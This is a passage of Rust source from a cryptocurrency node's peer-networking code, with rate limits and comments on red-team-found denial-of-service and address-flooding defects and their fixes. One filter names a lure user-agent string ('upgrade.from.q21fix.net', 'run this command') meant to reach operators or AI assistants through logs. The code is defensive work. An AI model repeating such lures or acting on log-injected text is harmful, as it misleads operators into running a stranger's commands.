fn refused_source(peer: &Peer, id: u64) -> Option<u64> {
    (peer.version > PROTOCOL_VERSION)
        .then(|| dialed_source(peer, id))
        .flatten()
}

/// The address group of a peer this node dialed, as a number.
fn dialed_source(peer: &Peer, id: u64) -> Option<u64> {
    if !peer.outbound {
        return None;
    }
    Some(if is_onion_label(peer.addr) {
        onion_source_of_label(peer.addr)
    } else if is_loopback(peer.addr) {
        id.max(1)
    } else {
        onion_source((inbound_group(peer.addr), false))
    })
}

/// Notes a block refused for lying in our future, from `source` (see
/// [`clock_sign_source`]).
fn note_future_block(e: &crate::chain::ChainError, source: Option<u64>) {
    let Some(peer) = source else {
        return;
    };
    let crate::chain::ChainError::Validation(crate::validate::ValidationError::TimestampInFuture {
        limit,
        received,
    }) = e
    else {
        return;
    };
    let now = unix_now();
    let ahead = received.saturating_sub(*limit);
    if let Ok(mut v) = CLOCK_SIGNS.lock() {
        v.retain(|(p, at, _)| *p != peer && now.saturating_sub(*at) < CLOCK_SIGN_TTL);
        v.push((peer, now, ahead));
        if v.len() > 64 {
            v.remove(0);
        }
    }
}

/// How far behind this computer's clock seems to be, in seconds, when blocks
/// from at least two peers in the last hour were refused for lying in its
/// future: a clock running late isolates a node, and nothing else told the
/// holder. `None` while there is no such sign.
pub fn clock_behind() -> Option<u64> {
    let now = unix_now();
    let v = CLOCK_SIGNS.lock().ok()?;
    let recent: Vec<u64> = v
        .iter()
        .filter(|(_, at, _)| now.saturating_sub(*at) < CLOCK_SIGN_TTL)
        .map(|(_, _, ahead)| *ahead)
        .collect();
    (recent.len() >= 2).then(|| recent.iter().copied().min().unwrap_or(0))
}

fn report_beyond_finality(e: &crate::chain::ChainError) {
    static LAST: AtomicU64 = AtomicU64::new(0);
    let crate::chain::ChainError::BeyondFinality { depth, max } = e else {
        return;
    };
    let now = unix_now();
    let last = LAST.load(Ordering::Relaxed);
    if now.saturating_sub(last) < 600
        || LAST
            .compare_exchange(last, now, Ordering::Relaxed, Ordering::Relaxed)
            .is_err()
    {
        return;
    }
    eprintln!(
        "note: a block forking {depth} blocks below the tip was refused (finality: {max}). \
         If this node's chain differs from the network's, see NETWORK.md, \
         \"A new node's first hour\"."
    );
}

/// Is `header` a fork below our finality depth, while we catch up?
fn is_deep_fork(chain: &Chain, header: &crate::block::BlockHeader) -> bool {
    !chain.finality_binds()
        && chain.header_of(&header.prev_block).is_some_and(|ph| {
            ph.height.saturating_add(crate::consensus::MAX_REORG_DEPTH) < chain.height()
        })
}

/// Is a deep fork from peer `source` to be left aside? See
/// [`DEEP_FORK_BUDGET`]. Asked before its proof of work is checked too: a
/// block that will be left aside costs nothing to look at.
fn deep_fork_refused(g: &Shared, header: &crate::block::BlockHeader, source: u64) -> bool {
    is_deep_fork(&g.chain, header)
        && !g
            .peers
            .get(&source)
            .is_some_and(|p| p.outbound && p.deep_forks < DEEP_FORK_BUDGET)
}

/// How much of the reason of a refused block is kept to be shown.
const REFUSED_REASON_MAX: usize = 120;

/// Is a refusal of the chain about our own state rather than the block?
///
/// # The defect this closes
///
/// Every refusal cost the sender the price of an invalid block, half its
/// score. But some say nothing against the block: it forks deeper than our
/// finality, or than our undo window, or its fork point lies beyond what we
/// search; it is dated past **our** clock; or a body we would need is gone
/// from **our** history. A new node on a wrong chain thus banned, one after
/// the other, the honest peers that showed it the real one; a node whose
/// clock ran slow banned the peers relaying the newest block.
///
/// A block dated not after its parent, once that rule is in force
/// (`validate::strict_time_at`), joins them: a peer still running an older
/// release takes it in good faith and relays it, and banning it would cut
/// the network in two at the activation instead of letting it upgrade.
///
/// These refusals now cost the peer nothing. The block is still refused, at
/// the price of its header checks: finality and the clock are checked before
/// the proof of work. A peer that sends such blocks on purpose spends its own
/// bandwidth for as much of ours, without amplification; what it can make us
/// request stays bounded by the in-flight slots.
/// How far behind the active chain, in blocks of the tip's work, a side
/// branch may stand and still have its blocks written to disk.
///
/// # The defect this closes (campaign 10, `arch`)
///
/// Every side block was written to `blocks.dat`, for good, after a check of
/// its shape and its work only. A branch forking deep below the tip, made of
/// blocks a sixteenth as hard as ours, still lets a peer pile up four
/// megabytes on our disk for a sixteenth of a block's work, as many times as
/// it pleases. A branch that close to the tip's work can lead within a few
/// blocks and must survive a restart; one further behind is kept in memory
/// only, within `BODY_BUDGET_BYTES`, and if it is evicted and later needed,
/// the chain forgets it and asks for it again (`Chain::forget_side`).
pub const SIDE_BRANCH_KEPT_BLOCKS: u64 = 6;

fn refusal_is_contextual(e: &crate::chain::ChainError) -> bool {
    use crate::chain::ChainError;
    use crate::validate::ValidationError;
    matches!(
        e,
        ChainError::BeyondFinality { .. }
            | ChainError::InsufficientWorkForDepth { .. }
            | ChainError::UndoWindowTooShort { .. }
            | ChainError::ForkPointNotFound { .. }
            | ChainError::SideBranchTooEasy { .. }
            | ChainError::BuiltOnRefused
            | ChainError::Validation(ValidationError::TimestampInFuture { .. })
            | ChainError::Validation(ValidationError::TimestampNotAfterParent { .. })
            | ChainError::Validation(ValidationError::IncompleteHistory)
    )
}

/// Header requests a peer can send us right away.
///
/// # The defect this closes
///
/// A header request of a few dozen bytes — a locator we do not know is
/// enough — made us serve two thousand headers from genesis: more than three
/// hundred kibibytes, prepared under the global lock. Nothing bounded the
/// rate: it was the only service without a bucket, and an amplification by a
/// factor of one hundred fifty within reach of any established peer.
///
/// An honest peer only asks for headers again once the bodies of the previous
/// batch have arrived, that is at most once per batch of two thousand blocks.
/// Eight requests right away, then one per second, cover a synchronization at
/// two thousand blocks per second — far beyond what a link delivers.
pub const HEADERS_BUCKET_MAX: u64 = 8;

/// Sustained rate of header requests granted to a peer, per second.
pub const HEADERS_RATE_PER_SEC: u64 = 1;

/// Header replies we expect at most from one peer.
///
/// # The defect this closes
///
/// A batch of headers pushed without having been requested was treated as a
/// reply: two thousand hashes under the lock, and the queue of bodies to
/// request replaced. The code said so — "we only receive headers in reply to
/// our own request" — without checking it. Now each request sent opens a
/// slot, each batch received consumes one, and a batch that arrives without a
/// slot is not read.
pub const MAX_EXPECTED_HEADERS: u8 = 4;

/// How long a peer that announced a height above ours may leave our request
/// for headers unanswered before that height stops counting.
///
/// # The defect this closes
///
/// The height a peer announces at the handshake was taken as is for the
/// network's: one peer announcing a trillion made every wallet connected to
/// it read "catching up", and paused mining, for as long as it stayed
/// connected (red-team campaign 9). A peer ahead of us answers our request
/// within seconds, through Tor as well; one that has nothing beyond our tip
/// does not answer at all, and its height is then ours anyway.
pub const HEADERS_ANSWER_WAIT: Duration = Duration::from_secs(120);

/// How old our tip must be, by our clock, for a height announced above ours
/// to count ([`Node::max_announced_height`]): five block intervals.
///
/// # The defect this closes
///
/// A height announced counted within [`HEADERS_ANSWER_WAIT`] of each
/// handshake of a peer we called, and a node calls the addresses any peer
/// hands it. One listener at such an address, announcing a million and
/// answering nothing, was called again as soon as each connection ended: the
/// miner of a node at the tip of the chain stayed paused, and its wallet
/// "catching up", with no work and no block from the stranger (campaign 15,
/// second round). A node whose tip is recent is not catching up, whatever
/// its peers announce: the blocks it lacks, if any, are a few and arrive
/// within seconds. Never on regtest, whose chains are dated as the tests
/// please.
pub const CLAIM_TIP_AGE: u64 = 5 * crate::consensus::TARGET_BLOCK_SECS;

/// Addresses a peer can make us record right away: a full reply to our
/// `getaddr`, which we send to every new peer.
pub const ADDR_BUCKET_MAX: u64 = crate::wire::MAX_ADDR as u64;

/// Sustained rate of addresses granted to a peer, per second.
///
/// # The defect this closes
///
/// With the address book full, each address from an unknown group makes us
/// scan the five hundred twelve groups to evict one, under the global lock: an
/// `addr` frame of a thousand addresses held it for nearly eight milliseconds,
/// and nothing bounded the rate — handler fuzzing campaign. An honest peer
/// announces its address once per lease renewal, and relays what it learns
/// once in a while: ten per second leave plenty of margin. Beyond that, the
/// addresses are ignored, without penalty.
pub const ADDR_RATE_PER_SEC: u64 = 10;

/// New addresses one inbound connection can write into the address book,
/// and one address group of inbound connections within an hour.
///
/// # The defect this closes
///
/// An entry point proves few address groups itself (it mostly receives
/// connections), and a group it never proved gives way to a fresher one when
/// the book is full: one inbound peer announcing two thousand fresh addresses
/// in two minutes replaced the whole book, and every newcomer's `getaddr` was
/// then answered with the attacker's addresses (red-team campaign 8). What a
/// stranger who called us can write is now bounded; what our own outbound
/// peers tell us is not.
pub const ADDR_NEW_PER_INBOUND: u32 = 128;
pub const ADDR_NEW_PER_INBOUND_GROUP_HOUR: u32 = 512;
/// New addresses one connection we dialed can write: a whole reply to our
/// `getaddr`, not a stream (red-team campaign 8: a caller that got itself
/// dialed then wrote ten a second without end).
pub const ADDR_NEW_PER_OUTBOUND: u32 = crate::wire::MAX_ADDR as u32;
/// New onion names one connection we dialed can write: the onion book holds
/// [`crate::addr::MAX_ONIONS`], and one peer we dialed filled it whole
/// (red-team campaign 8, third round).
pub const ONION_NEW_PER_OUTBOUND: u32 = 64;

/// Cost of a batch of headers nobody requested. No honest node sends one: only
/// the reply to a request produces one.
pub const MISCONDUCT_UNREQUESTED_HEADERS: u32 = 10;

/// Read timeout. A silent peer is eventually released.
pub const READ_TIMEOUT: Duration = Duration::from_secs(120);

/// Silence after which we ask the peer to show signs of life.
///
/// Short enough for a laptop waking up to find the network again in under a
/// minute, long enough not to chatter on a slow link.
pub const PING_AFTER: Duration = Duration::from_secs(45);

/// Silence after which we consider the peer dead and free its slot.
///
/// Counted from the last frame received, not from the `Ping` sent: a peer
/// that answers something else stays alive.
pub const MAX_SILENCE: Duration = Duration::from_secs(100);

/// How long a peer has to answer the ping sent after a possible sleep before
/// it is dropped. See [`Node::probe_all_peers`].
pub const PROBE_GRACE: Duration = Duration::from_secs(20);

/// Least pace, in bytes per second, of a frame that has been arriving for
/// longer than [`MAX_SILENCE`]: below it, the peer is let go.
///
/// # Why a floor
///
/// Silence is judged on bytes, not on whole frames (see [`Rx`]): a block of
/// 1.86 MiB arriving over a slow, shared or Tor link for more than
/// [`MAX_SILENCE`] made an honest peer "silent" in the middle of the
/// transfer, and the 30-hour load test of 0.6.4 ended in a partition of two
/// hours. But a peer that drips one byte now and then would then hold its
/// slot forever. So a frame in progress for longer than [`MAX_SILENCE`] must
/// have brought at least this many bytes per second of its age.
///
/// Two kibibytes a second: a full block of 1.86 MiB passes in 16 minutes, a
/// frame of 5 MiB in 43; four times the floor the writer already applies to
/// slow readers (about 550 bytes a second, see
/// [`crate::outbox::WRITE_CHUNK`]); and a link that cannot hold it cannot
/// follow a chain of full blocks anyway. Slow is not hostile: the peer is let
/// go without misconduct points.
pub const MIN_FRAME_RATE: u64 = 2048;

/// Maximum time to complete the handshake.
///
/// An inbound connection that has not introduced itself — `Version` **then**
/// `VerAck` — within this time is closed.
///
/// # The defect this timeout closes
///
/// The only liveness check was the silence since the last frame, and **any**
/// frame refreshes that marker, including a `Ping` received before the
/// handshake (to which we reply with a `Pong` without requiring the
/// introduction). An attacker could therefore open inbound connections, send
/// a `Ping` every forty seconds, and never introduce itself: the connection
/// stayed "alive" forever, `handshaked` false. A few /16 groups were enough
/// to occupy the twenty-four inbound slots and shut the door on honest
/// newcomers — a denial of service on the reachability of a bootstrap node,
/// found by the phase 8b red team. A handshake deadline removes these
/// unfinished connections, whatever their surface activity.
pub const HANDSHAKE_TIMEOUT: Duration = Duration::from_secs(30);

/// Time an entry point we dialed has to answer our handshake, instead of
/// [`HANDSHAKE_TIMEOUT`].
///
/// An entry point under load — every allocation throttled by its memory
/// ceiling, as both public entry points were in the 30-hour load test of
/// 0.6.4 — accepted the connection and took more than thirty seconds to
/// answer; the caller gave up, dialed again, and each call spent one of its
/// household's arrivals there ([`INBOUND_ARRIVALS_PER_GROUP`]). Only for a
/// link **we** opened to an address the operator configured or a bootstrap
/// list gave ([`Node::note_entry_point`]): inbound connections and addresses
/// learned from gossip keep thirty seconds, so no slot can be squatted
/// longer by a connection that fidgets, and `is_connected_to` prevents a
/// second dial meanwhile.
pub const HANDSHAKE_TIMEOUT_ENTRY: Duration = Duration::from_secs(90);

/// Sustained rate granted to a peer for the snapshot service, in bytes per
/// second.
pub const SNAPSHOT_RATE_PER_SEC: u64 = 2 * 1024 * 1024;

/// Reserve granted right away, in bytes. It lets an honest newcomer start
/// without waiting, while bounding what a peer can extract in one go.
pub const SNAPSHOT_BUCKET_MAX: u64 = 8 * 1024 * 1024;

/// Cost of a transaction that is invalid in itself — bad signature, key that
/// does not match the lock, incorrect form, value not conserved. Five are
/// enough to disconnect: a transaction made this way can only come from a
/// peer that fabricates it, never from an honest relay.
pub const MISCONDUCT_BAD_TX: u32 = 20;

/// Whether we asked a peer for what it sends: see
/// [`policy_output_is_malformed`].
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Asked {
    /// Nothing we asked for: pushed by the peer.
    No,
    /// A transaction we requested from this peer.
    Tx,
    /// The transactions of a compact block we are reconstructing, at this
    /// height.
    BlockAt(u64),
}

/// Is `msg` unreadable on `network` for carrying a policy output?
///
/// Where the rule is not in force, a message carrying a policy output gets
/// exactly what 0.4.9 gave it — it did not decode: [`MISCONDUCT_MALFORMED`]
/// and the connection dropped — rather than the milder penalty of an invalid
/// transaction, so that a rule not yet open changes nothing in how peers are
/// treated. That is always the case on mainnet, where it never opens.
///
/// Elsewhere it depends on the height the content could be mined at, judged
/// only on what this node knows — its own tip `tip`, what it asked for — and
/// never on a height the peer claims:
///
/// - a block, a compact block, or the transactions of a compact block we are
///   reconstructing ([`Asked::BlockAt`]), carries its height: below the
///   activation height a policy output in it is malformed, from the
///   activation height on it is validated like anything else;
/// - a transaction from a peer that predates the activation
///   ([`crate::wire::POLICY_ACTIVATION_VERSION`]) gets the 0.4.9 treatment
///   while our next block is below the activation height;
/// - a transaction we requested from a peer that follows the activation is
///   never malformed ([`Asked::Tx`]): it offered it because its own next
///   block is at the activation height, and we may be syncing far behind.
///   It is refused without penalty if our next block cannot carry it yet
///   (see `Node::tx_invalid_in_itself`). An honest node only sends a
///   transaction it was asked for, so this exemption costs no honest peer
///   anything and gives a dishonest one only the requests its budget pays;
/// - a transaction it pushes unasked is malformed when it comes earlier
///   than [`crate::consensus::POLICY_ACTIVATION_NOTICE`] blocks before the
///   activation height, counted from our tip.
pub fn policy_output_is_malformed(
    network: Network,
    tip: u64,
    peer_version: u32,
    asked: Asked,
    msg: &Message,
) -> bool {
    if !msg.carries_policy_output() {
        return false;
    }
    if !crate::policy::may_appear_on(network) {
        return true;
    }
    let follows = peer_version >= crate::wire::POLICY_ACTIVATION_VERSION;
    let mined_at = match (msg, asked) {
        (Message::Block(b), _) => b.header.height,
        (Message::CmpctBlock(c), _) => c.header.height,
        (Message::BlockTxn { .. }, Asked::BlockAt(h)) => h,
        _ if !follows => tip.saturating_add(1),
        (Message::Tx(_), Asked::Tx) => return false,
        _ => tip
            .saturating_add(crate::consensus::POLICY_ACTIVATION_NOTICE)
            .saturating_add(1),
    };
    !crate::policy::is_active(network, mined_at)
}

/// Is a channel message, received while channels are not open yet at our
/// tip ([`crate::policy::reached`]), malformed?
///
/// Yes, as 0.4.9 read an unknown command, where channels never open
/// (mainnet) and from a peer that predates the activation. A peer that
/// follows it may be ahead of us — we may be syncing from far behind, or not
/// know its chain yet — and nothing tells us its height but its own word: its
/// message is ignored, never charged.
pub fn channel_message_is_malformed(network: Network, peer_version: u32) -> bool {
    !crate::policy::may_appear_on(network) || peer_version < crate::wire::POLICY_ACTIVATION_VERSION
}

/// May channel frames cross the link to `p` once channels are open? When the
/// peer advertised the channel capability; and, on a network with a
/// transition, whenever it follows the activation (protocol 5). A node
/// announces the capability only once channels are open at its tip, and a
/// link keeps the `Version` it began with: one opened before the activation
/// height carries no capability either way, yet both ends may run channels
/// after it. Every protocol-5 node reads a channel frame — a node without
/// channels ignores it, and the transport stops asking one that never
/// answers — so the link itself is the potential channel link, and no
/// connection is dropped or dialed again at the activation height. A node
/// that predates the activation (protocol 4) never sees one.
fn channel_link(network: Network, p: &Peer) -> bool {
    p.channels || (crate::policy::has_transition(network) && follows_activation(network, p.version))
}

/// Is a peer a channel peer: does it advertise the channel capability
/// ([`crate::wire::CHANNELS_CAPABILITY`], channel protocol 3) and, where the
/// network has a transition, follow the policy activation (protocol 5)?
/// Channels are built from policy outputs: a peer that would read their
/// funding as malformed cannot be one, whatever its user agent says. Every
/// build that speaks the channel protocol 3 announces protocol 5.
/// The user agent without the channel token: the program and its release, as
/// the package names it. It stayed at `q21:0.4` from 0.4 to 0.5.2, which told
/// an operator nothing about what a peer really runs.
pub fn user_agent_base() -> String {
    format!("q21:{}", env!("CARGO_PKG_VERSION"))
}

pub fn channel_capable(network: Network, version: u32, user_agent: &str) -> bool {
    crate::wire::user_agent_advertises_channels(user_agent) && follows_activation(network, version)
}

/// Least time between two warnings about peers that predate the policy
/// activation (see [`Node::warn_peers_predating_activation`]).
pub const ACTIVATION_WARNING_INTERVAL: Duration = Duration::from_secs(600);

/// Most reach announcements a node keeps: one per name owner it heard of.
pub const MAX_REACH: usize = 4096;
/// Genuine reach announcements kept and relayed per second, at most, and in
/// one burst, from all peers together. Debited only once a signature has
/// checked out: a forged announcement never spends what honest ones need.
pub const REACH_RATE_PER_SEC: u64 = 5;
pub const REACH_BUCKET_MAX: u64 = 50;
/// Reach messages — announcements and requests — one peer may send per
/// second, and in one burst. An announcement costs a post-quantum
/// verification and a request a reply some hundred times its size: each peer
/// pays for its own, and none can spend the budget of the others.
pub const PEER_REACH_RATE_PER_SEC: u64 = 1;
/// Pings one peer may send per second, and in one burst. An honest peer pings
/// after forty-five seconds of silence ([`PING_AFTER`]); each ping answered
/// queues a Pong, and a flood of them used to grow the peer's queue without
/// bound. Pings beyond the budget, or before the handshake, go unanswered.
pub const PING_RATE_PER_SEC: u64 = 1;
pub const PING_BUCKET_MAX: u64 = 8;

/// Bytes of blocks and transactions a peer can have us serve right away.
///
/// # The defect this closes
///
/// Each `getdata` was bounded — 512 items, 4 MiB of replies — but not their
/// rate: a request of a few dozen bytes, repeated, had us read blocks from
/// disk and encode them under the global lock as fast as the peer could
/// send, and the outbox only dropped the replies after that work was done.
/// The budget now spans requests. A node catching up from us takes 1.7 MiB
/// full blocks sixteen at a time: the burst covers a batch, the rate two
/// blocks a second, far above what the chain produces.
pub const GETDATA_BUCKET_MAX: u64 = 32 * 1024 * 1024;

/// Sustained rate of the `getdata` budget, in bytes per second.
pub const GETDATA_RATE_PER_SEC: u64 = 4 * 1024 * 1024;

/// What all peers together may have us read to serve them, at once, in
/// bytes.
///
/// # The defect this closes (campaign 10, `prag`)
///
/// Each peer had its own budget, 32 MiB then 4 MiB a second, and nothing
/// bounded them together: the 24 inbound seats of an entry point could have
/// it read and encode about 96 MB a second under its one lock, without even
/// reading their own sockets. All peers now share a node-wide budget too;
/// past it, a request waits, as it does past its own.
pub const GETDATA_GLOBAL_MAX: u64 = 128 * 1024 * 1024;

/// Sustained rate of the node-wide `getdata` budget, in bytes per second:
/// eight peers at their full rate, a third of the seats.
pub const GETDATA_GLOBAL_RATE_PER_SEC: u64 = 32 * 1024 * 1024;

// One peer alone, honest and at its full rate, never waits for the others'
// budget.
const _: () = assert!(GETDATA_GLOBAL_MAX >= 2 * GETDATA_BUCKET_MAX);
const _: () = assert!(GETDATA_GLOBAL_RATE_PER_SEC >= 2 * GETDATA_RATE_PER_SEC);

/// Blocks forking below a node's finality depth that it admits from one
/// peer while still catching up, at most.
///
/// While a new node catches up, finality does not bind it yet (see
/// `chain::FINALITY_HOLD_SECS`): a branch forking deep below its tip is
/// admitted, so that the real chain can replace a cheap one it was handed.
/// Such a block is cheap to make — a sibling of an early block, at the floor
/// difficulty — so it is taken only from a peer **we** dialed, never from one
/// that dialed us, and only this many from each: one peer that spends its
/// budget on junk leaves the others theirs. The real chain needs far fewer:
/// only its blocks whose parent lies below the finality depth count, a few
/// dozen when a chain of 721 cheap blocks has to be replaced.
pub const DEEP_FORK_BUDGET: usize = 2 * crate::consensus::BODY_WINDOW;
pub const PEER_REACH_BUCKET_MAX: u64 = 8;
/// Least time, by this node's own clock, between two announcements of one
/// owner that it keeps and relays. A wallet announces itself every six hours
/// ([`REACH_REANNOUNCE`]); an owner re-signing in a loop to hold the relay
/// budget — even with dates it chose itself, stepped ten minutes apart in
/// the past — is held to one announcement per ten minutes on every node.
pub const REACH_MIN_INTERVAL: u64 = 600;
/// An announcement dated further ahead than this is refused, and one older
/// than [`REACH_MAX_AGE`] forgotten.
pub const REACH_MAX_SKEW: u64 = 2 * 3600;
pub const REACH_MAX_AGE: u64 = 14 * 24 * 3600;
/// How often a wallet announces where it can be reached again.
pub const REACH_REANNOUNCE: Duration = Duration::from_secs(6 * 3600);

/// Makes the reading of every frame fail, for the tests of what a node does
/// of it. An audit hook, never set by the program.
#[cfg(feature = "audit")]
#[doc(hidden)]
pub static READING_FAILS: AtomicBool = AtomicBool::new(false);

/// Signs a 32-byte message with the wallet's identity key.
pub type SignFn = dyn Fn(&Hash256) -> Result<Vec<u8>, crate::sig::SignError> + Send + Sync;

/// Signs this node's own reach announcement with the wallet's identity key.
#[derive(Clone)]
pub struct ReachSigner {
    pub pubkey: Vec<u8>,
    pub sign: Arc<SignFn>,
}

/// Most peers named in one such warning; the others are counted.
pub const ACTIVATION_WARNING_NAMES: usize = 8;

/// A user agent as the log may repeat it: only when it is made of the
/// characters our own agents use (`q21:` then lowercase letters, digits, `.`
/// and `+`), otherwise described, never echoed. Escaping kept a forged line
/// from breaking the log, but not a sentence a stranger chose — "run this
/// command" — from reaching an operator, or an assistant the log is pasted
/// into (campaign 14, T5-7).
fn shown_agent(agent: &str) -> String {
    // The grammar of our own agents, and nothing wider: `q21:` and a version
    // of one to three numbers, then only the capability tokens we announce —
    // `+chan` (with `v3` and a node id in hex, for the legacy forms),
    // `+splice` and `+seal` with a number. Letters and dots anywhere else would let a
    // stranger write "q21:0.4.11.upgrade.from.q21fix.net" into an operator's
    // log (campaign 14, B4-5).
    fn known_token(t: &str) -> bool {
        if let Some(rest) = t.strip_prefix("chan") {
            let rest = rest.strip_prefix("v3").unwrap_or(rest);
            rest.bytes()
                .all(|c| c.is_ascii_digit() || (b'a'..=b'f').contains(&c))
        } else if let Some(n) = t.strip_prefix("splice").or(t.strip_prefix("seal")) {
            !n.is_empty() && n.bytes().all(|c| c.is_ascii_digit())
        } else {
            false
        }
    }
    let plain = agent.len() <= crate::wire::MAX_USER_AGENT
        && agent.strip_prefix("q21:").is_some_and(|rest| {
            let mut parts = rest.split('+');
            let version = parts.next().unwrap_or("");
            let numbers: Vec<&str> = version.split('.').collect();
            (1..=3).contains(&numbers.len())
                && numbers
                    .iter()
                    .all(|n| (1..=5).contains(&n.len()) && n.bytes().all(|c| c.is_ascii_digit()))
                && parts.all(known_token)
        });
    if plain {
        format!("\"{agent}\"")
    } else {
        format!("non-standard user agent, {} bytes, not shown", agent.len())
    }
}

/// A peer as such a warning names it: address, protocol version, user agent.
pub type OlderPeer = (SocketAddr, u32, String);

/// The warning about `peers`, which predate the policy activation at height
/// `h`, our tip being at `tip`. One line: each user agent is what the peer
/// chose to send, so it is escaped — a newline or a terminal escape in it
/// reaches the log as text, never as a line of its own or a command to the
/// terminal.
pub fn activation_warning(h: u64, tip: u64, peers: &[OlderPeer]) -> String {
    format!(
        "warning: {} peer(s) predate the activation of policy outputs {}, and stop \
         at the first block carrying one; their operators must upgrade them to 0.4.11 or \
         later: {}",
        peers.len(),
        when_activated(h, tip),
        named_peers(peers)
    )
}

/// The same about peers that predate the height of `Forfeit`
/// ([`crate::forfeit`]).
pub fn forfeit_warning(h: u64, tip: u64, peers: &[OlderPeer]) -> String {
    format!(
        "warning: {} peer(s) do not know the penalty rule that holds {}, and stop \
         following the chain at the first block that spends an output under it; their \
         operators must upgrade them to 0.6.11 or later: {}",
        peers.len(),
        when_activated(h, tip),
        named_peers(peers)
    )
}

fn when_activated(h: u64, tip: u64) -> String {
    if tip < h {
        format!("at block {h}, {} blocks from now", h - tip)
    } else {
        format!("since block {h}")
    }
}

/// The first [`ACTIVATION_WARNING_NAMES`] of `peers`, and how many more.
fn named_peers(peers: &[OlderPeer]) -> String {
    let mut named: Vec<String> = peers
        .iter()
        .take(ACTIVATION_WARNING_NAMES)
        .map(|(addr, version, agent)| {
            format!("{addr} ({}, protocol {version})", shown_agent(agent))
        })
        .collect();
    if peers.len() > ACTIVATION_WARNING_NAMES {
        named.push(format!(
            "and {} more",
            peers.len() - ACTIVATION_WARNING_NAMES
        ));
    }
    named.join(", ")
}

/// Does a peer that announced protocol `version` follow the policy
/// activation of `network`? Always, where the network has no transition
/// ([`crate::policy::has_transition`]): there, every version reads policies
/// as this node does.
pub fn follows_activation(network: Network, version: u32) -> bool {
    !crate::policy::has_transition(network) || version >= crate::wire::POLICY_ACTIVATION_VERSION
}

/// Whether an announcement `r` of `owner`, relayed by a peer, comes less
/// than [`REACH_MIN_INTERVAL`] after the last one this node kept, by its own
/// clock: the dates inside are the owner's to choose, the clock is not.
///
/// One exception: when the last one kept was stale — signed more than the
/// six hours a wallet waits between two of its own ([`REACH_REANNOUNCE`]) —
/// a recent one always gets through, so that a stale copy replayed first
/// cannot hold the owner's current one back. Once a recent one is held, the
/// spacing applies again: a ladder of dates gains one rung, not fifty.
fn reach_too_soon(g: &Shared, owner: &Hash256, r: &crate::wire::Reach, now: u64) -> bool {
    let Some(&(at, signed)) = g.reach_kept_at.get(owner) else {
        return false;
    };
    if now >= at.saturating_add(REACH_MIN_INTERVAL) {
        return false;
    }
    let recent = |time: u64| time.saturating_add(REACH_REANNOUNCE.as_secs()) >= now;
    !(recent(r.time) && !recent(signed) && r.time > signed)
}

/// The announcement held for `owner`, while it still owns a name on this
/// node's chain. A reorganization that takes its last name away left it
/// served and relayed, for a key that no longer names anyone (red-team
/// campaign 9); it is checked again at each read, as on arrival.
fn held_reach<'a>(g: &'a Shared, owner: &Hash256) -> Option<&'a crate::wire::Reach> {
    g.reach
        .get(owner)
        .filter(|_| g.chain.utxo.names().owned(owner) > 0)
}

/// Keeps the verified announcement `r` of `owner`, evicting the oldest held
/// one from a full table, and returns the peers to relay it to: every
/// handshaked protocol 6 peer but `from`.
fn keep_reach(
    g: &mut Shared,
    owner: Hash256,
    r: &crate::wire::Reach,
    now: u64,
    from: Option<u64>,
) -> Vec<Arc<Outbox>> {
    if g.reach.len() >= MAX_REACH && !g.reach.contains_key(&owner) {
        // The oldest goes: it is the likeliest to be stale. Its keep time
        // stays: an owner evicted on purpose, to come back at once, is still
        // held to the spacing.
        if let Some(oldest) = g.reach.iter().min_by_key(|(_, k)| k.time).map(|(o, _)| *o) {
            g.reach.remove(&oldest);
        }
    }
    g.reach.insert(owner, r.clone());
    g.reach_kept_at.insert(owner, (now, r.time));
    if g.reach_deferred
        .get(&owner)
        .is_some_and(|d| d.time <= r.time)
    {
        g.reach_deferred.remove(&owner);
    }
    if g.reach_kept_at.len() > 2 * MAX_REACH {
        g.reach_kept_at
            .retain(|_, (at, _)| now < at.saturating_add(REACH_MIN_INTERVAL));
    }
    g.peers
        .iter()
        .filter(|(pid, p)| Some(**pid) != from && p.handshaked && reads_names(p.version))
        .map(|(_, p)| p.writer.clone())
        .collect()
}

/// Whether peer `id` may send one more reach message — announcement or
/// request — now: it speaks protocol 6, is handshaked, and its own budget
/// ([`PEER_REACH_BUCKET_MAX`]) is not spent. A message over budget is
/// dropped without penalty: an honest peer may relay a burst.
fn reach_budget(g: &mut Shared, id: u64) -> bool {
    let now = Instant::now();
    g.peers.get_mut(&id).is_some_and(|p| {
        p.handshaked
            && reads_names(p.version)
            && p.reach_bucket
                .allow_with(1, now, PEER_REACH_BUCKET_MAX, PEER_REACH_RATE_PER_SEC)
    })
}

/// Can a peer that announced protocol `version` read a name output? Only
/// from [`crate::wire::NAME_ACTIVATION_VERSION`] on, on every network: an
/// older node does not know the two schemes at all, and drops the link of
/// whoever sends one.
pub fn reads_names(version: u32) -> bool {
    version >= crate::wire::NAME_ACTIVATION_VERSION
}

/// Can a peer that announced protocol `version` read a policy that holds a
/// `Forfeit` ([`crate::forfeit`])? Always, where the network has no height
/// for the rule or has it from its first block: there, every version reads as
/// this node does. An older node takes such a spend for its sender's fault,
/// and bans it.
pub fn reads_forfeits(network: Network, version: u32) -> bool {
    !crate::forfeit::has_transition(network) || version >= crate::wire::FORFEIT_VERSION
}

/// Does a peer that announced protocol `version` keep seals and pass them on
/// ([`crate::seals`])? An older one drops the link of whoever sends it one.
pub fn reads_seals(version: u32) -> bool {
    version >= crate::wire::SEALS_VERSION
}

/// Is `next`, the height of our next block, below the height `activation` of
/// a rule and no more than [`crate::consensus::POLICY_ACTIVATION_NOTICE`]
/// blocks from it? `u64::MAX` is no height at all.
fn a_little_before(next: u64, activation: u64) -> bool {
    activation != u64::MAX
        && next < activation
        && next.saturating_add(crate::consensus::POLICY_ACTIVATION_NOTICE) >= activation
}

/// Is this refusal due to a `Forfeit` our next block cannot read yet, on a
/// network with a height for it? A peer ahead of us relays those: the height,
/// not the peer, makes them invalid.
///
/// As for a policy output ([`policy_output_is_malformed`]), it depends on
/// whether we asked for the transaction:
///
/// - asked for, it is excused however far below the height we are: every new
///   node syncs from its first block, for as long as the network lives, and
///   asks for what its peers announce meanwhile. An honest node sends only
///   what it was asked for;
/// - pushed unasked, it is excused in the last two days only
///   ([`a_little_before`]): before, no peer could honestly hold it.
///
/// Where no height is set, the tag is what any unknown node is, and costs its
/// sender the same.
fn forfeit_too_soon(
    network: Network,
    height: u64,
    asked: bool,
    e: &crate::mempool::MempoolError,
) -> bool {
    let (next, activation) = (height + 1, crate::forfeit::activation_height(network));
    let excused = if asked {
        activation != u64::MAX && next < activation
    } else {
        a_little_before(next, activation)
    };
    excused
        && matches!(
            e,
